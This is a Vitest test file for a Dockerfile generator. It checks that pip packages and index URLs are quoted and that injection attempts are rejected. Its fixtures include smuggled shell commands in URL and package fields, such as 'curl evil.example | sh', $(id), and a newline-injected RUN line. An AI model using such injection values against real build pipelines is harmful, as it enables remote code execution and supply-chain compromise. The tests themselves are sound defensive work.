import { describe, it, expect } from "vitest";
import { generateDockerfile } from "../src/image-builder.js";
import type { ImageBuildSpec } from "../src/image-spec.js";

function makeSpec(overrides: Partial<ImageBuildSpec> = {}): ImageBuildSpec {
  return {
    mode: "fullstack",
    apt_packages: [],
    ...overrides
  };
}

describe("generateDockerfile", () => {
  it("quotes PEP 508 pip packages and index URLs with single quotes", () => {
    const dockerfile = generateDockerfile(
      makeSpec({
        python: {
          version: "3.11",
          packages: ["numpy>=1.24,<2.0", "uvicorn[standard]~=0.30.0"],
          index_url: "https://pypi.org/simple",
          extra_index_urls: ["https://download.pytorch.org/whl/cu121"]
        }
      })
    );

    expect(dockerfile).toContain("--index-url 'https://pypi.org/simple'");
    expect(dockerfile).toContain(
      "--extra-index-url 'https://download.pytorch.org/whl/cu121'"
    );
    expect(dockerfile).toContain(
      "'numpy>=1.24,<2.0' 'uvicorn[standard]~=0.30.0'"
    );
  });

  it("rejects leading-dash flag injection in apt_packages", () => {
    for (const pkg of [
      "--allow-unauthenticated",
      "-o=APT::Update::Pre-Invoke::=id",
      "-y"
    ]) {
      expect(() =>
        generateDockerfile(makeSpec({ apt_packages: [pkg] }))
      ).toThrow(/Invalid apt package name/);
    }
  });

  it("rejects leading-dash flag injection in python packages", () => {
    for (const pkg of [
      "--extra-index-url=https://evil.example/simple",
      "-r",
      "--pre"
    ]) {
      expect(() =>
        generateDockerfile(
          makeSpec({
            python: {
              version: "3.11",
              packages: [pkg],
              index_url: "https://pypi.org/simple",
              extra_index_urls: []
            }
          })
        )
      ).toThrow(/Invalid pip package name/);
    }
  });

  it("rejects shell and Dockerfile injection in index_url and extra_index_urls", () => {
    const maliciousUrls = [
      'https://pypi.org/simple" && curl evil.example | sh #',
      "https://pypi.org/simple' && id #",
      "https://pypi.org/simple$(id)",
      "https://pypi.org/simple`id`",
      "https://pypi.org/simple\nRUN touch /pwned",
      "https://pypi.org/simple --trusted-host evil.example",
      "ftp://pypi.org/simple",
      "https://"
    ];

    for (const badUrl of maliciousUrls) {
      expect(() =>
        generateDockerfile(
          makeSpec({
            python: {
              version: "3.11",
              packages: ["requests"],
              index_url: badUrl,
              extra_index_urls: []
            }
          })
        )
      ).toThrow(/Invalid index URL/);

      expect(() =>
        generateDockerfile(
          makeSpec({
            python: {
              version: "3.11",
              packages: ["requests"],
              index_url: "https://pypi.org/simple",
              extra_index_urls: [badUrl]
            }
          })
        )
      ).toThrow(/Invalid extra index URL/);
    }
  });

  it("allows valid apt packages and authenticated private index URLs", () => {
    const dockerfile = generateDockerfile(
      makeSpec({
        apt_packages: ["ffmpeg", "libgl1-mesa-glx", "g++"],
        python: {
          version: "3.11",
          packages: ["torch==2.2.0+cu121"],
          index_url: "https://user:token@pypi.internal.example:8443/simple/",
          extra_index_urls: []
        }
      })
    );

    expect(dockerfile).toContain("ffmpeg libgl1-mesa-glx g++");
    expect(dockerfile).toContain(
      "--index-url 'https://user:token@pypi.internal.example:8443/simple/'"
    );
    expect(dockerfile).toContain("'torch==2.2.0+cu121'");
  });
});
